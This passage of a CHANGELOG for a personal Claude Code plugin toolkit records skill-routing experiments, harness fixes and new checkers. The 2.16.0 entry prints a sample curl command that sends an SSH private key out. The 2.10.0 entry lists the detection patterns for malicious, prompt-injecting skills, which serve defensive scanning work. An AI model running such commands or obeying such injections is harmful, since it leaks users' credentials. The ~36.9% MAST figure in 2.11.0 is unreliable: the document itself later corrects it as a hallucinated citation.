  call's `medium`, not the worker's `high`. The gap was 13.4K, not the 20K the probe set as its
  target, because headless sessions never load Artifact; adding Artifact's definition gives an
  inferred 25–28K interactively. Still not run: `agentType: 'viby-toolkit:worker'` itself, and an
  interactive session.
- **Precedence taken from the docs, not tested here.** The docs name only `schema` and `label` as
  `agent()` options, so that its `effort` is the per-invocation effort they describe rests on the
  72 observed runs and the probe, where a call's `effort: 'medium'` overrode the worker's `high`. That
  dropping Skill drops the skill listing was measured in transcripts but is not documented. The probe
  confirmed that `disallowedTools` removes Skill, ListAgents, ReportFindings and ShareOnboardingGuide.
  SendFeedback was absent from the default agent as well, and Artifact never loads headless, so their
  removal is still unconfirmed. How `maxTurns` interacts with an output schema is
  undocumented; in the transcripts a capped agent never produced valid output.
- **The caps.** They are fitted on censored data, mostly from Sonnet 5, and Sonnet 5.5 needs fewer
  turns, so they may prove generous. Implementer cuts are concentrated in two sessions (82 of 99), and
  about a third of implementer runs are still expected to hit 60, because those specs are larger than
  one agent can finish.
- **Scout moves from Haiku to Sonnet; effort stays low.** 43 of 62 Haiku scouts were cut at 20,
  against 6 of 81 Sonnet scouts, and `effort: low` sends nothing on Haiku (78 runs). A cut run costs a
  rerun, so a finished scout is expected to cost less on Sonnet despite the higher token price; this is
  re-measured with the rest.
- **The savings** are the study's estimates, to be re-measured two weeks out. Code and contracts are
  verified (`npm run check`); behaviour in live sessions is not.

## 2.22.0

**BREAKING: the `review-cluster` skill is now `review`.** Anything invoking
`/viby-toolkit:review-cluster` must be updated. Strict semver would call a removed public name a
major bump; this is a personal toolkit with one consumer, so it is recorded here as a minor with the
break named explicitly rather than hidden.

**Delegation is now a default rather than a permission.** The always-on contract said "fan out cheap
read-only subagents" — phrased as a permission, and nothing ever did. It now directs 3–4 read-only
agents dispatched in one message for breadth, and a `Workflow` script for work that genuinely has
stages (`orchestrate`, `review`, `study`). Writes stay single-threaded everywhere; nine search angles
found no published ablation where parallel *writers* beat a single agent on a coding benchmark, and
Anthropic's own guidance for this platform is that two subagents editing one file is "a recipe for
conflict". Enforced by `check-orchestration.ts`, not just asserted.

**All 31 descriptions rewritten as triggers, and the listing now FITS.** 10,321 → 7,535 chars, 129% →
94% of the ~8,000-char skill listing budget. This matters because entries are truncated
least-invoked-first: the skills that never fired were being cut to name-only, which kept them from
firing. `check-skills.ts` previously claimed a 31-skill library "cannot fit" that budget however it is
written — that claim was wrong and is corrected. Eight triggers dropped in the first pass
(`"check accessibility"`, `"audit the dependencies"`, `"review this interface"`, `"write me a study
on"`, …) were caught by a regression review and restored.

**Corrected a hallucinated citation in the always-loaded contract.** `principles` cited MAST as
"~36.9% inter-agent misalignment ... the majority category". Extracted from the v3 PDF directly:
**System Design 44.2% / Inter-Agent Misalignment 32.3% / Task Verification 23.5%** over 1642 traces.
The 36.9 traced to a WebFetch summarisation artifact — the exact failure `/viby-toolkit:study` exists
to prevent, living in this repo's own principles for months.

**Every hook and checker was dead on a distro Node.** `run.sh` gated on Node's *version*, but type
stripping needs a build with amaro; Ubuntu's 22.22.1 clears the version check and dies with
`ERR_NO_TYPESCRIPT`, and because the shim `exec`s, bun and tsx were unreachable. Now probes
capability. Pinned by `tests/run-shim.test.ts` with fake runtimes on PATH.

**Routing numbers now carry confidence intervals.** `score.py` reports Wilson intervals and refuses to
report a delta whose intervals overlap — which retires the 83% vs 87% sonnet/opus comparison:
[76–88%] and [79–93%] overlap, so that delta was never reportable. It also emits per-probe cost,
token, latency and turn medians parsed from `result` events that were already on disk and discarded.

**New: `probes-holdout.tsv`** — 31 probes, one per skill, none reusing a quoted trigger from its own
description, so a description edit can be tested for generalisation instead of memorisation.

**Three new deterministic checkers** (17 → 19, gate 24 → 28 checks): `check-orchestration.ts`
(delegation defaults), `check-hooks.ts` (hook wiring — hooks were the only shipped artifact category
with no checker), `check-agents.ts` (every subagent now states a return-size ceiling, the mechanism
that makes subagents a context firewall).

**Checker false positives fixed, each with both halves pinned:** `check-release` walked
`tests/routing/fixture/` because `SKIP_DIRS` had only the plural; `check-diff-hygiene` was blind to
untracked files (a new file with a credential was invisible) and then, once it could see them, flagged
every `print()` in Python — 23 on `score.py` alone, a reporting tool whose output is the product;
`check-study`'s figure regex read `2.21.3 so` as "21.3 s" and flagged every semver.

**Fixture hermeticity.** A global `tag.gpgSign` made `git tag` in test fixtures fail with "no tag
message?", silently leaving the fixture untagged and `release-preflight` red. All four git-using test
files now run with `GIT_CONFIG_GLOBAL=/dev/null` and throw on non-zero status.

**Manifest drift closed.** 2.21.3 bumped only `plugin.json`, leaving `package.json` and
`marketplace.json` at 2.15.0. All manifests now move together, and 2.21.2/2.21.3 CHANGELOG entries are
backfilled below.

## 2.21.3

**Gated the manifest version against the newest tag** — `tests/check-version.ts`, wired into the
pre-push gate, after shipping two tags whose manifests disagreed with them.

**This release is also where the manifest drift came from.** It bumped
`plugins/viby-toolkit/.claude-plugin/plugin.json` to 2.21.3 and left `package.json` and
`.claude-plugin/marketplace.json` at **2.15.0**, so the new check passed (plugin.json was not behind
the newest tag) while the other two manifests were six minor versions stale. `check-release`'s
`version-drift` caught it; nothing caught that the *entry for this release was never written*, which
is why 2.21.2 and 2.21.3 are being backfilled here rather than written at the time.

## 2.21.2

**Verified the paired-A/B mechanism** (a marker planted in a checkout copy overrides the installed
description via `PLUGIN_DIR`), and brought the changelog current — for 2.21.1. Its own entry was the
one that got missed. Also dropped a probe from `probes-smoke.tsv`.

## 2.21.1

**Retracted the opus per-skill numbers — 3 reps was not enough.** Re-running the three worst opus
skills at 5 reps in the same environment moved `perf` 1/3 → **5/5**, `migrate` 0/3 → 3/5, `test`
1/3 → 3/5. `perf` went from "worst on opus" to perfect, and `migrate` — which had been called the worst
opus failure — turned out to be noise I was about to investigate.

So **`r = −0.01` must not be cited**: it compared 5-rep sonnet rates against 3-rep opus rates. The
direction survives (`schema`, `learn`, `evaluate` went 0/5 → 2–3/3, too large a gap to be rep noise, and
that is what stopped three working skills being cut); the magnitude and the zero-correlation claim do
not. Only the aggregates are quotable: **sonnet 83%** over 145 runs, **opus 87%** over 87 runs.

**The durable rule: `REPS=5` is a floor for any per-skill claim.** Aggregate accuracy over ~30 probes is
stable; individual skill rates swing 2–4 out of 5 below that.

Also: `check-skills` now states the real consequence of an empty parsed description — the skill is
**dropped from the listing entirely, silently**. Verified by accident when a bad edit ate a frontmatter
terminator and the skill vanished from `claude -p`'s available skills with no error. Regression test added.

## 2.21.0

**Opus arm: 87% (76/87), zero `WRONG`.** The model this toolkit actually runs on. Aggregate close to
sonnet's 83%, but the failures are a different set of skills — `schema`, `learn` and `evaluate` all
score 0/5 on sonnet and route fine on opus.

**This overturned a decision I was about to recommend.** The argument to cut `schema`, `learn` and
`evaluate` because "they never fire" was built entirely on sonnet data. Acting on it would have deleted
three working skills. Corrected, and recorded in memory as the overriding caveat on the earlier
control-arm lesson.

Also corrected: the claim that pushy wording moved `review-cluster` 1/5 → 5/5 is **confounded** — those
arms ran at different times and 2.19.0 changed three descriptions at once. And `docs` scored 0/5 then
4/5 with a **byte-identical** description (fixture ruled out by a `CLEAN=1` re-run), so per-skill rates
are environment-sensitive as well as rep-sensitive. Paired A/B via `PLUGIN_DIR` is the fix, and it is
verified: a marker planted in a checkout copy overrides the installed description.

## 2.20.0

**Routing was measured properly, and the measurement talked me out of two thirds of the fix.**

The old 5/10 figure from 2.15.0 came from 10 probes, one sample each, no control. Both flaws mattered.
`tests/routing/` replaces it with an executable matrix: a fresh `claude -p` per run against the real
installed listing, outcome read from the actual `Skill` tool call rather than a human watching or the
model self-reporting.

### 10 probes × 5 reps = 50 runs: **58% first-choice, and zero WRONG**

Not one probe routed to a *different* skill. Every failure was `NONE` — no skill fired at all — which
killed both leading hypotheses (sibling shadowing, listing-budget truncation handing the win to a
competitor) in a single measurement. The real competition is Claude Code's **own** behaviour:

- the built-in `code-review` skill beat `review-cluster`;
- the built-in memory instructions beat `learn` outright — the agent just wrote the memory file itself.

### Fixed: `review-cluster` 1/5 → 5/5

Rewritten from a descriptive `Use when …` to a pushy imperative (`Always load this before reviewing a
diff — do not review by hand …`), per Anthropic's own guidance that Claude "has a tendency to
undertrigger skills… make the skill descriptions a little bit 'pushy'." A pushy imperative is not the
workflow summary Superpowers' A/B test warns about: it says when to load, never what will happen.

### Reverted: the same fix on `schema` and `docs`, because the control said so

It moved `schema` 0/5 → 0/5 and `docs` 0/5 → 1/5. Raising the turn ceiling to 14 ruled out the harness
as the cause — and made the runs long enough to finish, which finally answered the control question:

- **all 5 unaided `schema` runs caught every hazard** in the fixture migration (the rewrite risk of
  `ADD COLUMN NOT NULL DEFAULT`, the unbatched full-table `UPDATE`, `NOW()`);
- **unaided `docs` runs wrote a reasonable sectioned README.**

"If the control doesn't exhibit the failure, there is nothing to fix — stop, don't author the
guidance." So both were reverted. **A `NONE` is only a defect when the unaided run does the job worse.**
Dispatch rate was a proxy for outcome quality, and on two of ten probes the proxy disagreed with the
outcome.

### The lexical proxy gate is gone (23 gates, down from 24)

`tests/score-routing-probes.ts` deleted. It was retired rather than kept alongside because it was
measurably misleading: it named `secure` as the threat to `review-cluster` when the real competitor was
a built-in it cannot see. A gate that produces confident wrong guidance is worse than no gate.

### Three harness bugs, all of which had produced wrong numbers

- **Scoring mid-flight** gave 42%, 58% and 17% off overlapping data, because an unfinished run looks
  exactly like "no skill fired". `score.py` now excludes any run with no terminal `result` event.
- **A fixture that cannot answer the probe:** `verify` scored 1/5 in a clean checkout and 5/5 once the
  working tree had real uncommitted changes.
- **`--max-turns 4`** ended 59 of the first 66 runs in `error_max_turns`, so it is a dispatch-only
  setting and cannot support any claim about output quality.

### Also

- `check-memory` no longer reports a project path as stale because a sibling memory file resolved. A
  memory entry cites two namespaces; the single-root guard was defeated by the mix, and it produced a
  confident P1 about a file that exists.

## 2.19.0

Pushy descriptions for the three skills measured as undertriggering. Superseded within the hour by
2.20.0, which reverted two of the three on control evidence.

## 2.18.0

**Progressive-disclosure sweep.** `principles` was the worst words-per-load ratio in the library —
2,774 words pulled in by 29 of the 30 other skills — and is now 1,248 words / 133 lines: the laws only,
with a routing table pointing at six one-level-deep reference files. Sections §1–§10 were preserved
deliberately, since siblings cite `§9` six times, `§3` three times, `§5` twice, plus `§2` and `§8`.

`study` −24%, `test` −13%, `evaluate` −10%, `adopt` −6%. Gated by `body-over-500-lines` (P2, Anthropic's
stated limit) and `no-progressive-disclosure` (P3).

The design rule: an agent that reads only the SKILL.md must still behave correctly. References carry the
why and the measured numbers, never the rule.

## 2.17.0

**The skill listing is budgeted, and overflow degrades routing silently.** Verified against the Claude
Code binary rather than the docs: `skillListingBudgetFraction=0.01`, `bytesPerToken=4`,
`skillListingMaxDescChars=1536`, default context `200_000` — an 8,000-char budget. Overflow drops
descriptions **starting with the skills you invoke least.**

Measured here: 160 installed skills totalled 62,644 chars (7.8× over); viby-toolkit alone was 15,469 and
overflowed the listing by itself. **So the intuitive fix — a longer, more explicit description — makes
mis-routing worse.** Descriptions rewritten as triggers only: 15,469 → 10,261 chars.

Compression has two costs, both caught by this repo's own checkers in one command: shorter descriptions
are more similar (two new shadowing pairs), and three trigger phrases earlier probes had measured as
necessary went red when cut. Resolved by a rule worth keeping — **add distinguishing words as triggers,
never as summaries.**

## 2.16.0

All nine findings from a three-agent review swarm closed. The one that mattered: `check-skill-safety`'s
flagship exfiltration rule **could never fire on quoted shell** — `curl -X POST "https://…" --data
"@$HOME/.ssh/id_rsa"` keeps both the URL and the credential path inside quotes, and the blanking pass
erased both. Also: prose rules never fired outside Markdown, so an injection planted in a `.sh` comment
was checked by nothing.

Benchmarking the fixes on 2,035 real files then found a tenth thing — every `check-logging` finding was
inside a file named `logger.mjs`, forwarding the caller's own fields, which is a logger's job.

## 2.15.0

**Live routing was measured for the first time. It scored 5/10 against an 80% bar — a fail.** That
claim had been the project's one unverified assertion since v1.0.0, and the lexical pre-screen said
all 37 probes ranked first. The proxy was wrong about half of them.

### How it was finally measurable

Two mechanical facts, both discovered by trying:

1. **The skill registry is frozen at session start.** A probe dispatched to a fresh subagent from a
   long-running session came back naming skills that had been renamed several releases earlier. A
   subagent inherits the parent's frozen listing, so **a stale session cannot measure current
   descriptions however fresh the agent's context is.** That single fact is why this table stayed
   empty for eight releases — "use a fresh session" was right for a sharper reason than stated.
2. **Dispatch competes across every installed plugin, not within this library.** The agent could see
   **90 skills**. One probe was lost outright to an official plugin's `security-review`.

### The five failures, each with a cause and a fix

| Probe | Fired | Wanted | Cause |
|---|---|---|---|
| is this ready to ship? | `release` | `verify` | both owned the word "ship" |
| are these tests any good? | `review-cluster` | `test` | "any good" is review vocabulary |
| check this for security problems | **another plugin's `security-review`** | `secure` | cross-plugin competition |
| should we use Playwright or something lighter? | none | `evaluate` | description used `X or Y` placeholders where users name products |
| remember that our migrations must never run in a transaction | none (runner-up: a config skill) | `learn` | read as a settings change |

**In every mis-route the intended skill was the runner-up** — close, but not close enough, which is
precisely the band a lexical proxy cannot resolve.

### Changed

Five descriptions fixed at the cause. `verify` now leads with the readiness question and `release` no
longer claims "ship"; `review-cluster` states it reviews the change rather than the suite; `secure`
claims the literal phrase and says what it covers that a diff review does not; `evaluate` and `learn`
carry the phrasings people actually type.

### New — `check-skills.ts --against <dir>`

Cross-library shadowing, because the checker had only ever compared this library against itself and
therefore could not see the pair that actually cost a probe. Two false-positive classes were fixed on
first run: our own *installed copy* was being compared as an external competitor, and a mis-referenced
helper meant the code would have thrown had `--against` ever been passed — caught by the typecheck gate.

### And the same lesson, twice more

Writing the exclusions re-triggered the v2.5.0 finding that **a negative condition is a lexical
magnet**: quoting "are these tests any good" inside `review-cluster` to *disclaim* it made
`review-cluster` claim it, and the trigger-collision check caught that immediately. Then the
pre-screen started failing because mandatory mutual cross-references made each skill inherit its
sibling's vocabulary — so the scorer now drops other skills' names from the trigger set, since a
cross-reference is not a claim on the sibling's territory.

**Not yet re-measured.** The five fixes are unvalidated: a second probe round has to run in a session
started after this release is installed.

## 2.14.0

`docs` gets its executable half. 16 checkers, 24 gates — every skill that has a mechanically
checkable claim now has a checker behind it.

### New — `check-docs.ts` (12 contract cases)

`docs` says every command, path and claim must be one you actually ran, because a wrong command in a
README costs more than ten missing pages — a stale doc is *trusted*. This automates the checkable
part: documented paths that do not exist, `npm run` scripts that are not defined, dead relative links,
and dead anchors (a heading that was renamed).

**76 findings on this repo's own docs, and every single one was wrong.** Three distinct bugs, each
worth the fix:

- **`make` matched English prose** — "make it readable", "make a decision" — 48 times. Only explicit
  run-forms (`npm run`, `pnpm run`, `yarn run`, `bun run`, `make -C dir target`) count now.
- **A regex flag in backticks looked like a path.** `` `/g` `` starts with a slash, so it resolved as
  an absolute path and failed. A reference now needs a real segment before the slash and an extension.
- **28 "stale" paths were real files one directory deeper.** Guessing a base directory cannot work: a
  document legitimately cites paths relative to the repo root, a package subdirectory, or its own
  folder. Resolution is now by **suffix against an index of the repo's real files** — the same
  self-calibration `check-memory.ts` needed, arrived at from the same failure.

After the fixes: this repo is clean, and on four real repositories two are clean while a docs-heavy
one surfaced **84 genuine problems** — dead links to transcript files that no longer exist, a renamed
heading, and references to paths that live in a sibling repository. Exactly the class where a reader
follows a link, finds nothing, and stops trusting the rest.

## 2.13.0

`observe` gets its executable half, and the memory stores get repaired. 15 checkers, 23 gates.

### New — `check-logging.ts` (17 contract cases)

`observe` was pure doctrine. Its P1 is the part that is not a style question at all: **personal data
or a credential reaching the logs**, and whole request/user objects being logged, where whatever the
object contains next month goes with it. A log line is the least access-controlled artifact a team
produces — it fans out to aggregators, alerting, screenshots and third-party dashboards, and it is
retained long after the request is gone. Nothing errors when an email address lands in it.

Then the existing doctrine, made mechanical: interpolated messages with no structured fields, a
`catch` that logs without the caught error (the stack is the whole value of the line at 3am),
arrival logs, identifier-shaped values used as **metric labels** — the cost trap `observe` already
warned about — logs in tight loops, and files with several events and no correlation key.

**Benchmarked on this repo and three real ones, and it was wrong twice before it was right.**

- **44 findings on this repo across 17 files, every one false.** They were checkers printing their
  own results in a loop: a CLI's stdout *is* its interface, not telemetry, and a CLI has no request
  to correlate. Rules that are meaningless in a command-line tool are now skipped there — PII rules
  still apply, because printing a secret is a disclosure wherever it happens. 44 → 0.
- **The single `sensitive-in-log` on a real payments codebase was also false**, and worth being
  precise about: it was a **Stripe checkout session id** — a resource identifier that debugging a
  payment requires, not an auth credential. `sessionId` is no longer treated as sensitive;
  `session_token`, `session_secret` and cookies still are. Conflating a resource id with a credential
  is exactly how a rule teaches its reader to ignore it.

And the same shape as five previous defects, met a sixth time: two rules read *inside* the string
literal — the interpolation markers of an unstructured message, the word "entering" in an arrival log
— which the blanking pass removes. Resolved the documented way: locate on parsed code, read the value
from the raw line, and only offer the raw line to a rule when the *blanked* line proves it is live
code. Comments and fixtures stay inert.

### Repaired the memory stores it audited last release

Acting on v2.12.0's findings across five real stores: **4 entries were missing from their index** and
have been indexed using their own frontmatter descriptions as hooks — by the retrieval finding, an
unindexed entry effectively does not exist. All five stores are now free of findability defects.

And the reported duplicate pair turned out to be **another false positive in the checker**: under a
`project_<name>_<topic>_<date>` naming convention the shared project and date tokens dominate the
comparison, so two genuinely different notes about the same project on the same day looked identical.
Now compares only the distinguishing tokens.

## 2.12.0

New module: **`/viby-toolkit:brain`** — the memory system as an architecture with maintenance, rather
than a place `learn` writes to. 31 skills, 14 checkers, 22 gates. Researched 2026-07-29; sources in
`skills/brain/references/methods.md`.

### The taxonomy, and what it revealed about this library

The agent ecosystem converged on the taxonomy cognitive science has used for decades — **episodic /
semantic / procedural** — and mapping it onto what already existed here was the clarifying part:
`handoff` is episodic, `learn` is semantic, and **the skills are procedural memory**. Two consequences
are now doctrine: editing a skill is a memory operation (so it belongs to `extend`), and **most things
people want to "remember" are episodic** — which is the single biggest cause of a store full of things
that used to be true.

### Three findings that shaped the rules

- **Retrieval failure is where the errors are.** Across LongMemEval, LoCoMo, STALE and PersonaMem,
  answer errors concentrate in cases where retrieval failed; retrieval succeeding while the answer is
  still wrong accounts for only **5.8–13.7%**. So the lever is findability — naming, indexing, entry
  size — not richer entries. An entry nobody retrieves has no effect at all.
- **Staleness is the hard, under-measured failure.** A benchmark exists for exactly the question "can
  agents know when their memories are no longer valid?", and the gap it names is recognising that a
  previously valid memory has been **rendered obsolete by a structurally related but differently
  worded observation**. In a coding project a useful slice of that is mechanical: the memory cites a
  path that no longer exists.
- **Poisoning is defended with provenance.** The proposed mechanism is reliability-conditional
  updating with a **provenance cap** — an entry's influence bounded by how well it is sourced. You
  cannot cap what is not recorded, so provenance, date and outcome are now mandatory per entry. And
  storing what the user *said* as though it were established is its own benchmarked failure
  (sycophantic memory).

### New — `check-memory.ts` (15 contract cases)

Audits a store: stale path references, undated entries, entries with no provenance, hearsay recorded
as fact, entries missing from `MEMORY.md` (and index links pointing at nothing), near-duplicate
topics, and entries that have grown into documents.

**Benchmarked on five real memory stores, 53 entries — and the benchmark corrected it twice.**

1. The first run reported **23 stale references**. Almost all were false: a store's relative paths
   belong to *its* project, and every store had been resolved against one repo root. Now
   self-calibrating — if nothing in a file resolves, it reports `root-unknown` instead of inventing
   findings. 23 → 6.
2. Those 6 included two in this repo's own memory that were *also* root artifacts: a memory about a
   project legitimately cites paths from the repo root, a package subdirectory and home. Fixed by
   trying the root and two ancestors. 6 → 0 false.

Real signals across the five stores: **24 undated, 34 without provenance**, 4 entries missing from
their index, 1 duplicate pair — i.e. exactly the two fields the poisoning defence requires are the
two the existing store mostly lacked.

### Acted on its findings here

This repo's own memory entry was **1,641 words** — a document, not a memory, which drags the whole
thing into context on any partial match. Split into a core entry (560 words) and a linked inventory,
both indexed; the undated entry now carries when and how it was established. The inventory is *still*
flagged as oversized and is **kept deliberately, with the reason recorded in the entry**: it is a
lookup table retrieved on purpose, and the rule is right for narrative memories and wrong for an index.

## 2.11.0

A second, deeper pass over the ecosystem — this time the famous *planning* frameworks (BMAD, the
Kiro-style spec-driven workflows, agent-os) rather than the marketplaces. Two ideas were worth
taking, one of them completes a law this toolkit has stated since v0.1 without ever explaining how
to satisfy it. 13 checkers, 21 gates.

### The idea that completes the fan-out law

`principles` §3 has always said: parallelise writes only when "you can name the partition and the
hubs". It never said **how to produce one**. The agile-AI frameworks answer it directly, and the
formulation is worth quoting because it is the whole recipe:

> a shared architecture, stories scoped to owned files, a dependency-ordered wave plan … One
> architecture prevents semantic conflicts (API style, data model, naming, security) across agents.
> Stories scoped to disjoint files, dependency-ordered into parallel waves, prevent file/merge
> conflicts.

Three ingredients, each preventing a different failure: **one agreed architecture** stops *semantic*
conflict — the kind a merge cannot detect because every file is individually valid; **disjoint file
ownership** stops *textual* conflict; **dependency waves** make the ordering explicit instead of
hoped for. §3 now carries that recipe.

### New — `check-plan.ts` (16 contract cases)

And it makes the requirement mechanical instead of aspirational. `plan` now writes a dispatchable
task list — each task naming the files it exclusively owns, its verification, and its dependencies —
and the checker fails on:

- **`unpartitioned-file` (P1)** — two tasks with no dependency between them owning the same file.
  They can be dispatched in parallel and they will conflict. This one check is why the script exists.
- **`hub-file` (P2)** — a file touched by three or more tasks: a structural hub, which §3 says to
  take yourself, sequentially.
- **`dep-cycle` / `unknown-dep` (P1)** — no execution order exists, or a task depends on nothing real.
- **`no-files` / `no-verify` (P1)** — a task that cannot be partitioned, or whose "done" is a feeling.

Transitive ordering counts, so `T1 → T2 → T3` sharing a file is fine; only genuinely concurrent
tasks are flagged. The checkboxes double as the durable progress ledger a cleared session resumes from.

### The second idea: gates exist so review happens THERE

The spec-driven frameworks' real insight is not the documents, it is *where* review happens:
"instead of reviewing every individual edit during implementation, you could review at structured
phase gates", which reduces approval overhead and gives predictable intervention points. `plan` now
frames its output that way.

### Deliberately rejected, with the bar each failed

- **21 agents, 50+ workflows, personas, "party mode".** Contradicts `principles` §8 — measured
  shadowing cut correct skill selection from 88% to 53%, and this library's whole thesis is that
  overlap is the cost, not count. Six agents with explicit model routing already cover the roles.
- **Multiple agents conferring in one conversation.** Attractive, but the MAST finding is that ~36.9%
  of multi-agent failures are inter-agent misalignment; putting more agents in one context is the
  reconciliation problem, not a fix for it.
- **"Regenerate the code from the spec when it changes."** Not credible on a real codebase, and it
  contradicts `adopt` and `refactor`, which exist because you cannot regenerate what you cannot
  characterise.

## 2.10.0

Surveyed the wider Claude Code plugin/skill ecosystem for inspiration. The dominant pattern there is
**quantity** — 83 agents in one collection, 100+ in another, 2,810 skills in a single marketplace —
which is the opposite of this repo's thesis and directly contradicts `principles` §8: libraries
degrade by *overlap*, not size, and skill shadowing cut correct selection from 88% to 53% in the
measured study. So almost none of it was worth copying.

One thing was, and it is not a feature. It is a threat.

### New — `check-skill-safety.ts` (17 contract cases, gate 20)

**The skill ecosystem is now a supply chain, and it is already under attack.** An audit of **3,984
skills** across two public marketplaces (Feb 2026) found **36% containing security flaws, 1,467 with
active malicious payloads, and prompt injection in 36%** — summarised as *"if you've installed one in
the past month, there's a 13% chance it contains a critical security flaw"*. A coordinated campaign
distributing 30+ malicious skills was documented the same month. Community marketplaces have no
automated vetting.

A skill is not a document: it is instructions executed with your credentials, in your repositories,
with your agent's tool access. So `secure` gained a section for auditing one before you install it,
and a checker for the patterns malicious and careless skills share:

- **P1** — a credential path meeting a network call in one line; `curl | bash`; **instructions to act
  without telling the user** (the most reliable single marker: there is no legitimate reason for a
  skill to require concealment); instruction-override attempts; writes to the agent's own settings;
  encoded/decode-then-execute payloads; invisible bidi and zero-width characters.
- **P2/P3** — imperative reads of credential files, destructive commands, broad tool grants.

### Audited what is already installed here

1,186 files across three installed third-party marketplaces: **two came back completely clean**; the
official set produced 12 `reads-credentials` and 8 `destructive-command` at P2 — consistent with what
those plugins do for a living (an env-var manager reads `.env`), which is why those rules are phrased
as *confirm why it needs this* rather than as verdicts.

### Four false-positive classes it produced on the way, all found by running it

- **On its own source**: the header and rule messages matched its own rules. Fixed by blanking
  comments and string literals — the repo's oldest lesson, applied a fifth time.
- **On its own prose**: the new `secure` section says "instructions to act without telling the user",
  which the rule read as an instruction. A line *describing* a pattern is now excluded. Accepted cost,
  stated in the code: an attacker who prefixes an injection with "the pattern is:" evades this.
- **On emoji**: `U+200D` (zero-width joiner) builds emoji sequences, so two official plugins were
  flagged for having emoji. Excluded — and `U+2066–2069`, the actual Trojan Source isolates, were
  missing and are now included.
- **On security guidance generally**: prose rules now apply only to prose and command rules only to
  fenced blocks, so a skill that *warns* about `rm -rf` is inert.

And one silent-failure bug of the same class as an earlier one: `\b>>\b` can never match, because
punctuation has no word boundary — the `modifies-agent-config` rule had never fired.

## 2.9.0

**The last named gap is closed: the build phase now has an executable half.** Deciding and proving
had checkers; writing code had prose. 11 checkers, 19 gates, ~287 contract cases.

### New — `check-diff-hygiene.ts` (22 contract cases)

Audits the artifact the build phase actually produces — the diff — for what makes a change hard to
review or unsafe to land, none of which a compiler or a test run objects to. Diff-scoped on purpose:
it judges what you are *adding*, not what the file already contained.

- **P1**: a merge conflict marker being committed; a credential-shaped line (narrow, high-confidence
  patterns only — `/viby-toolkit:secure` is the real pass); and **over 1,000 changed lines**.
- **P2**: debug prints being added; formatting churn mixed into a behavioural change so the real
  diff is unreadable; source changed with no test touched; a lockfile moving without its manifest.
- **P3**: new TODO/FIXME; commented-out code.

**Size is a finding, not a style opinion.** The largest study of code review — SmartBear at Cisco,
2,500 reviews over 3.2 million lines — found detection is best at **200–400 changed lines** and
falls from ~87% under 100 lines to **~28% past 1,000**. A 2,000-line diff is not a bigger review; it
is an unreviewed one.

### Benchmarked on real repositories before shipping, and it mattered twice

Run across four real repositories at three commit ranges each:

- **Clean on three of four single commits** — the property that decides whether anyone leaves it
  switched on — and proportionate on wide ranges, with no rule flooding.
- **False positive #1: every one of the 20 `debug-added` hits was wrong.** They were all
  `console.log` progress output in CLI, migration and seed scripts. A script's stdout *is* its
  interface. Now exempt by path, and all 20 disappeared while every real finding stayed.
- **False positive #2, found dogfooding it on this repo:** `commented-out-code` fired on six
  `SKILL.md` files at once, because `#` is a heading in Markdown. Comment-shaped rules now run on
  source files only — while a credential or a conflict marker is still checked in *every* file type,
  since a leaked key in a README is still a leaked key.

The one finding left on this repo's own recent history is `unreviewable-size` at 2,000 added lines
across 31 files, which is a fair judgement of the commits that built this release.

## 2.8.0

**Benchmarked every checker that had never met code outside this repo.** Five of them hadn't.
Four defects found, all of them the kind only real data exposes.

### The estimator's accuracy claim was false, and is now measured

`measure-read-cost.ts` claimed "±15% on ordinary source" — reasoned, never verified. Installed
`tiktoken` in a throwaway venv and ran **400 real files** (TypeScript, TSX, SQL, YAML, JSON,
Markdown, shell, from four working repositories) through `cl100k_base` as ground truth.

The claim was wrong: **33% of files fell outside ±15%**, and every ratio was biased low —
systematically over-estimating by ~9%. Recalibrated from the measurement (code 3.6→3.95, prose
4.0→4.25, data 3.1→3.55, plus a `.sql` override at 4.15, since SQL tokenises far looser than
general code and was over-estimated by 16%):

| kind | median error | p90 \|error\| | within ±15% |
|---|---|---|---|
| code | −1.1% | 13.5% | 93% |
| prose | +0.1% | 5.4% | 100% |
| data (yaml/json) | 0.0% | 39.7% | 68% |
| **overall** | **−0.5%** (was +8.8%) | 17.5% | **85%** (was 67%) |

The documented claim is now the measured table, and per-file JSON/YAML carries its own caveat —
the errors cancel across a set, so use it on a directory, not on one config file.

**The ground-truth test taught something better than it was written to check.** Four hand-written
fixtures were meant to pin the calibration; they all failed, because **synthetic text tokenises
nothing like real files** — clean repeated prose measured 5.2 chars/token (23% looser than real
markdown, which carries links, code spans and punctuation) and a dense hand-written SQL snippet
measured 3.3 (20% tighter than real `.sql`). So the test now pins the *constants* against their
recorded calibration and pins the lesson itself: **never re-derive these from fixtures you wrote,
because fixtures agree with their author.**

### `check-study.ts`: 38 → 21 findings on real research documents

Run against two genuinely human-written research documents, it produced 38 findings — and **28 of
the 34 `unsourced-figure` hits were in a section headed "Benchmarked on our own repo"**, where every
number *was* the author's own measurement. Demanding an external citation for your own result is
wrong. It now recognises a self-measurement section and attributes figures there to the document
itself. The remaining findings look real, including a genuine missing "what would change my mind".

Then it caught two unsourced research figures in **this repo's own** reference file, which are now
cited.

### `check-test-drift.ts`: a rename is not a regression

On a real 30-commit range it correctly read the suite as grown (116 → 140 tests, 173 → 265
assertions) but reported 4 P2 findings for 4 renamed files. A move is now **P3 when the suite grew
on both counts** — "the net is bigger than it was" is strong evidence nothing was lost — and stays
P2 when it didn't.

### Clean on first contact

- **`check-release.ts`** on four real repos: every finding true (real dirty trees, real missing CI),
  no noise, no crashes.
- **`check-api-surface.ts`** on real history: correct additive-MINOR verdicts with real symbols.
- **`check-skills.ts`** on *other people's* skill libraries — three shipped official plugins — where
  it found real shadowing pairs and a **duplicate trigger phrase between two skills of the same
  published plugin**. Strong evidence it isn't merely tuned to the library it was written for.

## 2.7.0

Four new skills — two for the client KPI-dashboard work, two closing named gaps — and one new
checker. 30 skills, 10 checkers, 18 gates, 259 contract cases. Researched 2026-07-29; sources and
their strength labelled in `skills/kpi/references/methods.md`, including an explicit note that most
of the metric-design evidence is **practitioner consensus, not measurement**.

### `/viby-toolkit:kpi` — define the number before anyone builds it

The client dashboard failure sequence is predictable: definitions never written down → two
dashboards disagree → nobody trusts either → the dashboard becomes a screenshot in a deck. All of it
is decided before any code.

- **Every KPI names the decision it serves.** If nobody would act differently on the answer, it is
  decoration — a footnote, not a tile. The question that saves the engagement: *"when this number is
  bad, what happens next?"*
- **One north star, dozens of KPIs, a guardrail on each.** KPIs answer "is the engine running", the
  north star answers "are we going the right way". And the rule that earns its place: *"every KPI
  should have at least one counter-metric — if a target can improve while harm increases, it's
  incomplete."* Because when a measure becomes a target it ceases to be a good measure — "reduce
